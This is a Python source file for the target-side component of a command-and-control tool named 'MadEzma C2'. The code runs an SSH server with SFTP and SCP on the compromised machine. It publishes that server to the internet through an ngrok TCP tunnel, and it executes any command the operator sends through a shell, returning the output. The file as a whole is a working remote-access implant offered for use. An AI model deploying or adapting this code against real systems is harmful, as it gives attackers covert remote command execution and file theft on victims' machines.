#!/usr/bin/env python3
"""MadEzma C2 - server side (deployed on the target).

Runs an AsyncSSH (SSHv2) server locally, enabling SFTP and SCP, and
exposes it to the internet through an ngrok TCP tunnel. The operator
connects back using the private key (id_rsa) and executes arbitrary
commands via the AsyncSSH session channel.

Inspired by CalfCrusher's MaccaroniC2 (https://github.com/CalfCrusher/MaccaroniC2).

Usage:
    python3 mcz_server.py                 # start server + ngrok tunnel
    python3 mcz_server.py --no-tunnel     # local testing only (no ngrok)

Configuration:
    config.json (see template) or environment variables:
        MADZMA_PUB_KEY          inline authorized public key
        MADZMA_NGROK_TOKEN      ngrok authtoken
        MADZMA_LISTEN_HOST      local bind address (default 127.0.0.1)
        MADZMA_LISTEN_PORT      local bind port (default 8022)
"""

import argparse
import asyncio
import json
import os
import subprocess
import sys

import asyncssh
from pyngrok import ngrok

from madezma.banner import C, color, die, info, ok, print_banner, warn

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_CONFIG = os.path.join(BASE_DIR, "config.json")


def load_config(path: str) -> dict:
    """Load config.json, falling back to environment variables."""
    cfg = {
        "server": {"listen_host": "127.0.0.1", "listen_port": 8022, "pubkey_file": "id_rsa.pub"},
        "ngrok": {"auth_token": None, "api_key": None},
    }
    if os.path.exists(path):
        with open(path) as f:
            loaded = json.load(f)
        cfg["server"].update(loaded.get("server", {}))
        cfg["ngrok"].update(loaded.get("ngrok", {}))

    # Environment overrides
    cfg["ngrok"]["auth_token"] = os.environ.get("MADZMA_NGROK_TOKEN", cfg["ngrok"]["auth_token"])
    cfg["server"]["listen_host"] = os.environ.get("MADZMA_LISTEN_HOST", cfg["server"]["listen_host"])
    cfg["server"]["listen_port"] = int(os.environ.get("MADZMA_LISTEN_PORT", cfg["server"]["listen_port"]))
    return cfg


class MadEzmaServer:
    """AsyncSSH server with command execution + optional ngrok tunnel."""

    def __init__(self, cfg: dict, pubkey_path: str | None = None):
        self.cfg = cfg
        self.host = cfg["server"]["listen_host"]
        self.port = int(cfg["server"]["listen_port"])
        self.pubkey_file = pubkey_path or cfg["server"].get("pubkey_file", "id_rsa.pub")
        self.tunnels = []
        self.server = None

        # Authorized client key: prefer inline env key, else read the pubkey file
        inline_key = os.environ.get("MADZMA_PUB_KEY")
        if inline_key:
            authorized_key = asyncssh.import_authorized_keys(inline_key)
        else:
            if not os.path.exists(self.pubkey_file):
                die(f"Public key file not found: {self.pubkey_file} (run mcz_keys.py first)")
            with open(self.pubkey_file) as f:
                authorized_key = asyncssh.import_authorized_keys(f.read())
        self.authorized_key = authorized_key

        # Ephemeral RSA host key generated in RAM on every start
        server_key = asyncssh.generate_private_key("ssh-rsa")
        self.private_key = server_key.export_private_key("openssh")

    async def handle_client(self, process: asyncssh.SSHServerProcess) -> None:
        """Execute the received command and stream back the output."""
        client_ip = process.get_extra_info("peername")[0] if process.get_extra_info("peername") else "unknown"
        info(f"Session from {client_ip} - command: {process.command}")

        if self.tunnels:
            process.stdout.write(color(f"[tunnels] {self.tunnels}\n", C.DIM))
        process.stdout.write(f"[+] Executing command: {process.command}\n")

        try:
            output = subprocess.check_output(process.command, shell=True, stderr=subprocess.STDOUT)
            process.stdout.write(color(f"[+] Command executed successfully!\n\n{output.decode()}", C.GREEN))
        except subprocess.CalledProcessError as e:
            process.stdout.write(color(f"[!] Command returned non-zero exit status: {e.returncode}\n", C.RED))
            process.stdout.write(f"[+] Error output: {e.output.decode()}\n")

        await process.stdout.drain()
        process.exit(0)

    async def start(self) -> None:
        self.server = await asyncssh.listen(
            self.host,
            self.port,
            server_host_keys=self.private_key,
            authorized_client_keys=self.authorized_key,
            sftp_factory=True,
            allow_scp=True,
            process_factory=self.handle_client,
        )
        ok(f"AsyncSSH server listening on {self.host}:{self.port} (SFTP + SCP enabled)")

    def start_tunnel(self) -> None:
        """Open a TCP tunnel through ngrok to the local SSH port."""
        token = self.cfg["ngrok"].get("auth_token")
        if not token or token.startswith("INSERT"):
            die("ngrok auth token missing (set config.json -> ngrok.auth_token or MADZMA_NGROK_TOKEN)")
        ngrok.set_auth_token(token)
        ssh_tunnel = ngrok.connect(self.port, "tcp")
        self.tunnels = ngrok.get_tunnels()
        ok(f"ngrok TCP tunnel established: {ssh_tunnel.public_url}")


def main() -> None:
    parser = argparse.ArgumentParser(description="MadEzma C2 - AsyncSSH server (target side)")
    parser.add_argument("--config", default=DEFAULT_CONFIG, help="path to config.json")
    parser.add_argument("--no-tunnel", action="store_true", help="do not start the ngrok tunnel (local testing)")
    parser.add_argument("--pubkey", help="path to the authorized public key (id_rsa.pub)")
    parser.add_argument("--host", help="override listen host")
    parser.add_argument("--port", type=int, help="override listen port")
    args = parser.parse_args()

    print_banner()
    cfg = load_config(args.config)
    if args.host:
        cfg["server"]["listen_host"] = args.host
    if args.port:
        cfg["server"]["listen_port"] = args.port

    server = MadEzmaServer(cfg, pubkey_path=args.pubkey)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(server.start())
        if not args.no_tunnel:
            server.start_tunnel()
        else:
            warn("Running without ngrok tunnel - reachable only on the local network")
    except (OSError, asyncssh.Error) as exc:
        die("Error: " + str(exc))

    try:
        loop.run_forever()
    except KeyboardInterrupt:
        info("Shutting down MadEzma server")


if __name__ == "__main__":
    main()




